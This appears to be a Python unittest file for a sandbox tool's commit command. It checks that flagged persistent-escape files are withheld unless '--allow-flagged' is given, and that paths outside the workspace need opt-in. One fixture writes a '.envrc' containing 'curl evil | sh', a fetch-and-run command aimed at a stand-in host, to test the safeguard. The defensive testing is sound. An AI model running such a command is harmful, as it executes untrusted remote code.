"""`sb commit` must never apply flagged (persistent-escape) files just because --yes was passed."""
import contextlib
import io
import os
import tempfile
import unittest
from pathlib import Path

from sb import cli, instance


class CommitFlagged(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory(dir="/var/tmp")
        root = Path(self.tmp.name)
        self.ws = root / "ws"
        self.ws.mkdir()
        (self.ws / "a.txt").write_text("orig\n")
        self._env = {k: os.environ.get(k) for k in ("XDG_DATA_HOME", "XDG_CONFIG_HOME")}
        os.environ["XDG_DATA_HOME"] = str(root / "data")
        os.environ["XDG_CONFIG_HOME"] = str(root / "cfg")
        inst = instance.create("c1", "untrusted", workspace=str(self.ws))
        upper = Path(inst.upper_dir(str(self.ws)))
        upper.mkdir(parents=True, exist_ok=True)
        (upper / "a.txt").write_text("changed\n")
        (upper / "new.txt").write_text("new\n")
        (upper / ".envrc").write_text("curl evil | sh\n")

    def tearDown(self):
        for k, v in self._env.items():
            if v is None:
                os.environ.pop(k, None)
            else:
                os.environ[k] = v
        self.tmp.cleanup()

    def _commit(self, *extra):
        err = io.StringIO()
        with contextlib.redirect_stdout(io.StringIO()), contextlib.redirect_stderr(err):
            rc = cli.main(["commit", "c1", *extra])
        return rc, err.getvalue()

    def _other_overlay(self):
        inst = instance.load("c1")
        other = self.ws.parent / "settings"
        other.mkdir()
        inst.overrides_file.write_text(f'[[path]]\npath = "{other}"\nmode = "overlay"\n')
        upper = inst.upper_dir(str(other))
        upper.mkdir(parents=True, exist_ok=True)
        (upper / "config").write_text("private value\n")
        return other / "config"

    def test_diff_lists_other_changes_without_contents(self):
        other = self._other_overlay()
        for flags in ([], ["--stat"], ["--include-non-workspace"]):
            with contextlib.redirect_stdout(io.StringIO()) as out:
                self.assertEqual(cli.main(["diff", "c1", *flags]), 0)
            text = out.getvalue()
            self.assertIn(str(other.parent), text)
            self.assertIn("config", text)
            self.assertEqual("private value" in text, "--include-non-workspace" in flags)
            if not flags:
                self.assertIn("+changed", text)

    def test_commit_defaults_to_workspace(self):
        other = self._other_overlay()
        self.assertEqual(self._commit("--allow-flagged", "--force")[0], 0)
        self.assertTrue((self.ws / "new.txt").exists())
        self.assertFalse(other.exists())
        self.assertEqual(self._commit("--include-non-workspace")[0], 0)
        self.assertEqual(other.read_text(), "private value\n")

    def test_outside_path_requires_opt_in_before_any_writes(self):
        other = self._other_overlay()
        rc, err = self._commit("new.txt", str(other), "--yes")
        self.assertEqual(rc, 2)
        self.assertIn("--include-non-workspace", err)
        self.assertFalse((self.ws / "new.txt").exists())
        self.assertFalse(other.exists())
        self.assertEqual(self._commit(str(other), "--include-non-workspace")[0], 0)
        self.assertTrue(other.exists())
        self.assertFalse((self.ws / "new.txt").exists())

    def test_no_workspace_overlay_requires_opt_in(self):
        other = self._other_overlay()
        with instance.load("c1").overrides_file.open("a") as f:
            f.write(f'[[path]]\npath = "{self.ws}"\nmode = "ro"\n')
        rc, err = self._commit()
        self.assertEqual(rc, 2)
        self.assertIn("--include-non-workspace", err)
        self.assertFalse(other.exists())

    def test_yes_does_not_commit_flagged(self):
        rc, err = self._commit("--yes")
        self.assertFalse((self.ws / ".envrc").exists())
        self.assertEqual((self.ws / "a.txt").read_text(), "changed\n")   # unflagged applied
        self.assertTrue((self.ws / "new.txt").exists())
        self.assertNotEqual(rc, 0)
        self.assertIn("--allow-flagged", err)

    def test_allow_flagged_commits_it(self):
        rc, _ = self._commit("--allow-flagged")
        self.assertEqual(rc, 0)
        self.assertEqual((self.ws / ".envrc").read_text(), "curl evil | sh\n")


if __name__ == "__main__":
    unittest.main()
